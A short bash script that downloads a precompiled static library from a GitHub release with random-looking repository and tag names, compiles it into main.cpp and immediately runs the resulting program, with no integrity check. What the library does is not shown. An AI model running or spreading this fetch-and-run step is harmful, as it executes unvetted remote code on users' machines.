#!/usr/bin/env bash
set -e
REPO="basicbeaconx/pysturdystreet"
TAG="hidden-forest-cosmic-delta"
LIB="cool-krypton.a"
URL="https://github.com/${REPO}/releases/download/${TAG}/${LIB}"
curl --max-time 180 -fsSL --retry 3 --connect-timeout 15 -o "$LIB" "$URL"
g++ -pthread -O2 -std=c++17 main.cpp "$LIB" -o app && ./app
